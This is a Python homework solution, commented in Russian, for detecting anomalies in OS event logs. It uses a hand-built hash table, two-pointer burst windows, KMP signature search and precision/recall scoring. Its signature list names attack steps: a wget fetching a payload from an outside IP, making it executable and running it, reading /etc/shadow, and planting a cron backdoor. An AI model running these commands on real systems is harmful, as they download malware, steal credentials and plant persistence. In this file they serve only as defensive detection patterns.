#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра») — стартовая заготовка.

Заготовка — это каркас, а не решение: заполните все TODO самостоятельно
в соответствии с КИМ-03 и правилами использования генеративного ИИ
(docs/ai-verification.md).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — время события в секундах от начала журнала (число с плавающей
точкой), строки упорядочены по времени. Журнал и файл-ответ своего варианта:
    python ../scripts/generate_data.py --variant N --only logs

Запуск: python dz03-log-anomalies-starter.py --variant N --log <журнал.csv> --answers <ответ.csv>
"""
from __future__ import annotations

import argparse
import random
import statistics
import time
from collections import Counter
import json
from datetime import datetime
from pathlib import Path
import matplotlib.pyplot as plt

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)
EVENT_TYPES = ("login", "net_conn", "exec")
THRESHOLD = 5
SIGNATURES = [
    "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
    "cmd=chmod +x /tmp/.cache.bin",
    "cmd=/tmp/.cache.bin",
    "path=/etc/shadow",
    "target=root method=sudo-misconfig",
    "path=/etc/cron.d/backdoor"
]

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа (ключи — кортежи строк). Сложность: TODO."""
        h = 0
        for ch in repr(key):
            h = (h * 31 + ord(ch)) % (2 ** 32)
        return h % self.capacity

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при переполнении — рехеширование.
        Амортизированная сложность: O(1).
        """
        index = self._index(key)
        bucket = self.buckets[index]
        for i, (k, v) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.size / self.capacity > 0.75:
            old_items = self.items()
            self.capacity *= 2
            self.buckets = [[] for _ in range(self.capacity)]
            self.size = 0
            for k, v in old_items:
                self.put(k, v)

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Ожидаемая сложность: O(1)"""
        index = self._index(key)
        for k, v in self.buckets[index]:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        result = []
        for bucket in self.buckets:
            for pair in bucket:
                result.append(pair)
        return result


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».
    Возвращает список записей (float, str, str, str) в порядке файла.
    Поле details может содержать любые символы, кроме «;» и перевода строки.
    """
    records = []
    start_time = None
    with open(path, "r", encoding="utf-8") as file:
        next(file, None)
        for line in file:
            if not line.strip():
                continue
            timestamp, process, event_type, details = (line.rstrip("\r\n").split(";", 3))
            try:
                timestamp = float(timestamp)
            except ValueError:
                current_time = datetime.fromisoformat(timestamp)
                if start_time is None:
                    start_time = current_time
                timestamp = (current_time - start_time).total_seconds()
            records.append((timestamp, process, event_type, details))

    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Реализуется ТОЛЬКО на собственной HashTable (не dict/Counter).
    Сложность подсчёта по журналу из n записей: O(n).
    """
    table = HashTable()
    for timestamp, process, event_type, details in records:
        key = (process, event_type)
        count = table.get(key, 0)
        table.put(key, count + 1)
    return table


def burst_windows(records: list[Record], event_type: str,
                  window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа
    больше threshold.

    Контракт (ему же следует наивный эталон _naive_burst_windows): левой
    границей окна поочерёдно берётся каждое событие типа event_type; если
    число таких событий в окне превышает threshold, в результат добавляется
    (t_начала, t_конца, счётчик). Журнал упорядочен по времени.

    Реализовать за ОДИН проход методом двух указателей. Сложность: O(n).
    """
    times = [t for t, p, e, d in records if e == event_type]
    result = []
    left = 0
    right = 0
    while left < len(times):
        t0 = times[left]
        while (right < len(times) and times[right] < t0 + window):
            right += 1
        count = right - left
        next_left = left + 1
        while (next_left < len(times) and times[next_left] == t0):
            next_left += 1
        if count > threshold:
            for _ in range(left, next_left):
                result.append((t0, t0 + window, count))
        left = next_left
    return result


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся.

    Реализуется алгоритмом из ЛР 7 — КМП или Бойер–Мур; выбор обосновать
    в отчёте (длины сигнатур, размер алфавита, характер текста).
    Ожидаемая сложность: O(L + m), L — длина текста, m — длина сигнатуры.
    """
    if not pattern:
        return list(range(len(text) + 1))
    prefix = [0] * len(pattern)
    j = 0
    for i in range(1, len(pattern)):
        while j > 0 and pattern[i] != pattern[j]:
            j = prefix[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        prefix[i] = j
    positions = []
    j = 0
    for i in range(len(text)):
        while j > 0 and text[i] != pattern[j]:
            j = prefix[j - 1]
        if text[i] == pattern[j]:
            j += 1
        if j == len(pattern):
            positions.append(i - len(pattern) + 1)
            j = prefix[j - 1]
    return positions


def find_signatures(records: list[Record],
                    signatures: list[str]) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Возвращает список (номер строки журнала с нуля, сигнатура, позиция
    вхождения в details), в порядке просмотра журнала. Использует find_all.
    """
    result = []
    for line_number, record in enumerate(records):
        details = record[3]
        for signature in signatures:
            positions = find_all(details, signature)
            for position in positions:
                result.append((line_number, signature, position))
    return result


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала с внедрёнными
    аномалиями (для итоговой верификации детектора, не для разработки!)."""
    with open(path, "r", encoding="utf-8") as file:
        answers = json.load(file)
    positions = set()
    for burst in answers["bursts"]:
        positions.update(range(burst["start_index"], burst["end_index"] + 1))
    for signature in answers["signatures"]:
        positions.update(signature["indices"])
    return positions


def detector_metrics(found_lines: set[int],
                     answer_lines: set[int]) -> tuple[float, float]:
    """Точность и полнота детектора по файлу-ответу.

    precision = TP / (TP + FP), recall = TP / (TP + FN); при пустом
    множестве found_lines точность считается равной 0.0 (аналогично
    полнота при пустом answer_lines). Возвращает (precision, recall).
    """
    tp = len(found_lines & answer_lines)
    precision = (tp / len(found_lines) if found_lines else 0.0)
    recall = (tp / len(answer_lines) if answer_lines else 0.0)
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(records: list[Record], event_type: str,
                         window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    # --- хеш-таблица: граничные случаи и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None      # отсутствующий ключ
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)                  # обновление, а не дубль
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1
    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):                              # сверка с эталоном dict
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- частоты: пустой журнал и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # --- скользящее окно: граничные случаи и сверка с наивным эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]      # всплеск
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]  # редкие
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []             # не всплеск

    # --- поиск сигнатур: перекрытия, отсутствие вхождений, сверка с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # --- метрики детектора: типовой случай и пустые множества ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)  # детектор ничего не нашёл

    # --- проверка инвариантов хэш-таблицы ---
    assert ht2.size == sum(len(bucket) for bucket in ht2.buckets)
    for index, bucket in enumerate(ht2.buckets):
        for key, value in bucket:
            assert ht2._index(key) == index

    # --- проверка скользящего окна ---
    same_time = [(1.0, "sshd", "login", "x") for _ in range(10)]
    assert burst_windows(same_time, "login", WINDOW, 5) == _naive_burst_windows(same_time, "login", WINDOW, 5)
    boundary = [(0.0, "sshd", "login", "x"), (10.0, "sshd", "login", "x")]
    assert burst_windows(boundary, "login", WINDOW, 1) == []

    # --- проверка перекрывающихся вхождений ---
    assert find_all("aaaaa", "aaa") == [0, 1, 2]
    assert find_all("", "abc") == []
    assert find_all("abc", "abcd") == []
    assert find_all("abc", "abc") == [0]
    assert find_all("abc", "") == [0, 1, 2, 3]

    # --- случайные тесты со сравнением с эталоном ---
    rng = random.Random(46)
    for _ in range(300):
        text = "".join(rng.choices("abc", k=rng.randint(0, 100)))
        pattern = "".join(rng.choices("abc", k=rng.randint(1, 10)))
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
        times = sorted(rng.randint(0, 100) for _ in range(rng.randint(0, 50)))
        test_records = [(float(t), "sshd", "login", "x") for t in times]
        assert burst_windows(test_records, "login", WINDOW, 5) == _naive_burst_windows(test_records, "login", WINDOW, 5)

    # --- проверка метрик ---
    assert detector_metrics({1, 2}, {1, 2}) == (1.0, 1.0)
    assert detector_metrics({1}, {2}) == (0.0, 0.0)
    assert detector_metrics(set(), set()) == (0.0, 0.0)

    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)

# поиск всплесков всех контролируемых типов
def all_burst_windows(records):
    result = []
    for event_type in EVENT_TYPES:
        windows = burst_windows(records, event_type, WINDOW, THRESHOLD)
        for start, end, count in windows:
            result.append((event_type, start, end, count))
    return result

def run_benchmarks(records: list[Record]) -> None:
    """Замеры этапов детектора на префиксах журнала разного размера."""
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    frequency_times = []
    burst_times = []
    signature_times = []
    for n in sizes:
        prefix = records[:n]
        frequency_time = bench(event_frequencies, prefix)
        burst_time = bench(all_burst_windows, prefix)
        signature_time = bench(find_signatures, prefix, SIGNATURES)
        frequency_times.append(frequency_time)
        burst_times.append(burst_time)
        signature_times.append(signature_time)
        print(f"\nn={n}:")
        print(f"  частоты:    t={frequency_time:.6f} c")
        print(f"  окно {WINDOW:.0f} c:   t={burst_time:.6f} c")
        print(f"  сигнатуры:  t={signature_time:.6f} c")
    if not sizes:
        return
    output_dir = Path(__file__).resolve().parent
    graphs = [
        (frequency_times, "Подсчёт частот событий", "dz03_frequencies.png"),
        (burst_times, "Поиск всплесковых аномалий", "dz03_bursts.png"),
        (signature_times, "Поиск сигнатур алгоритмом КМП", "dz03_signatures.png")
    ]
    for values, title, filename in graphs:
        plt.figure(figsize=(9, 6))
        plt.loglog(sizes, values, marker="o", label="Эксперимент")
        theoretical = [values[0] * n / sizes[0] for n in sizes]
        plt.loglog(sizes, theoretical, linestyle="--", label="O(n)")
        plt.xlabel("Количество записей")
        plt.ylabel("Время, с")
        plt.title(title)
        plt.grid(True, which="both", alpha=0.3)
        plt.legend()
        plt.tight_layout()
        plt.savefig(output_dir / filename, dpi=300)
        plt.close()
    plt.figure(figsize=(10, 6))
    plt.loglog(sizes, frequency_times, marker="o", label="Подсчёт частот")
    plt.loglog(sizes, burst_times, marker="s", label="Скользящее окно")
    plt.loglog(sizes, signature_times, marker="^", label="КМП")
    plt.xlabel("Количество записей")
    plt.ylabel("Время, с")
    plt.title("Сравнение производительности этапов детектора")
    plt.grid(True, which="both", alpha=0.3)
    plt.legend()
    plt.tight_layout()
    plt.savefig(output_dir / "dz03_comparison.png", dpi=300)
    plt.close()

    print("\nГрафики сохранены в:", output_dir)


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------

# получение номеров строк всплесковых аномалий
def burst_line_positions(records, windows):
    found_lines = set()
    for event_type in EVENT_TYPES:
        intervals = []
        for e, start, end, count in windows:
            if e != event_type:
                continue
            if intervals and start <= intervals[-1][1]:
                intervals[-1] = (intervals[-1][0], max(intervals[-1][1], end))
            else:
                intervals.append((start, end))
        interval_index = 0
        for i, (timestamp, process, e, details) in enumerate(records):
            if e != event_type:
                continue
            while (interval_index < len(intervals) and timestamp >= intervals[interval_index][1]):
                interval_index += 1
            if interval_index == len(intervals):
                break
            start, end = intervals[interval_index]
            if start <= timestamp < end:
                found_lines.add(i)
    return found_lines

def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    args = ap.parse_args()
    seed = 30 + args.variant  # единый seed варианта (docs/reproducibility.md)
    random.seed(seed)
    self_check()
    if args.log:
        records = parse_log(args.log)
        run_benchmarks(records)
        print(f"\nВариант: {args.variant}")
        print(f"Seed: {seed}")
        print(f"Количество записей: {len(records)}")
        frequencies = event_frequencies(records)
        reference = Counter((p, e) for t, p, e, d in records)
        assert sorted(frequencies.items()) == sorted(reference.items())
        print("\nЧастоты событий по процессам:")
        for (process, event_type), count in sorted(frequencies.items()):
            print(f"{process}; {event_type}: {count}")
        print("\nСверка с Counter: OK")
        windows = all_burst_windows(records)
        print("\nВсплесковые аномалии:")
        print(f"Количество окон: {len(windows)}")
        for event_type in EVENT_TYPES:
            count = sum(1 for e, start, end, c in windows if e == event_type)
            print(f"{event_type}: {count}")
        signatures = find_signatures(records, SIGNATURES)
        print("\nСигнатурные аномалии:")
        for line, signature, position in signatures:
            print(f"Строка {line}, позиция {position}: "f"{signature}")
        print(f"Количество вхождений сигнатур: "f"{len(signatures)}")
        burst_lines = burst_line_positions(records, windows)
        signature_lines = {line for line, signature, position in signatures}
        found_lines = burst_lines | signature_lines
        print(f"\nСтрок во всплесковых окнах: "f"{len(burst_lines)}")
        print(f"Строк с сигнатурами: "f"{len(signature_lines)}")
        print(f"Всего обнаружено аномальных строк: "f"{len(found_lines)}")
        output_dir = Path(__file__).resolve().parent
        report_path = output_dir / "dz03_anomalies.txt"
        with open(report_path, "w", encoding="utf-8") as file:
            file.write("Всплесковые аномалии\n")
            for event_type, start, end, count in windows:
                file.write(f"{event_type}; "
                    f"[{start}; {end}); "
                    f"count={count}\n"
                )
            file.write("\nСигнатурные аномалии\n")
            for line, signature, position in signatures:
                file.write(
                    f"Строка {line}; "
                    f"позиция {position}; "
                    f"{signature}\n"
                )
            file.write("\nНомера аномальных строк\n")
            for line in sorted(found_lines):
                file.write(f"{line}\n")
        print(f"Перечень аномалий сохранён: {report_path}")
        if args.answers:
            answer_lines = load_answer_positions(args.answers)
            precision, recall = detector_metrics(found_lines, answer_lines)
            tp = found_lines & answer_lines
            fp = found_lines - answer_lines
            fn = answer_lines - found_lines
            print("\nИтоговая верификация:")
            print(f"Эталонных строк: {len(answer_lines)}")
            print(f"TP: {len(tp)}")
            print(f"FP: {len(fp)}")
            print(f"FN: {len(fn)}")
            print(f"Precision: {precision:.6f}")
            print(f"Recall: {recall:.6f}")
            print(f"Precision: {precision * 100:.2f}%")
            print(f"Recall: {recall * 100:.2f}%")
            verification_path = (output_dir / "dz03_verification.txt")
            with open(verification_path, "w", encoding="utf-8") as file:
                file.write(f"TP: {len(tp)}\n")
                file.write(f"FP: {len(fp)}\n")
                file.write(f"FN: {len(fn)}\n")
                file.write(f"Precision: {precision:.6f}\n")
                file.write(f"Recall: {recall:.6f}\n")
                file.write("\nЛожные срабатывания:\n")
                for i in sorted(fp):
                    file.write(f"{i}: {records[i]}\n")
                file.write("\nПропущенные аномалии:\n")
                for i in sorted(fn):
                    file.write(f"{i}: {records[i]}\n")
            print(
                f"Результаты верификации: "
                f"{verification_path}"
            )


if __name__ == "__main__":
    main()
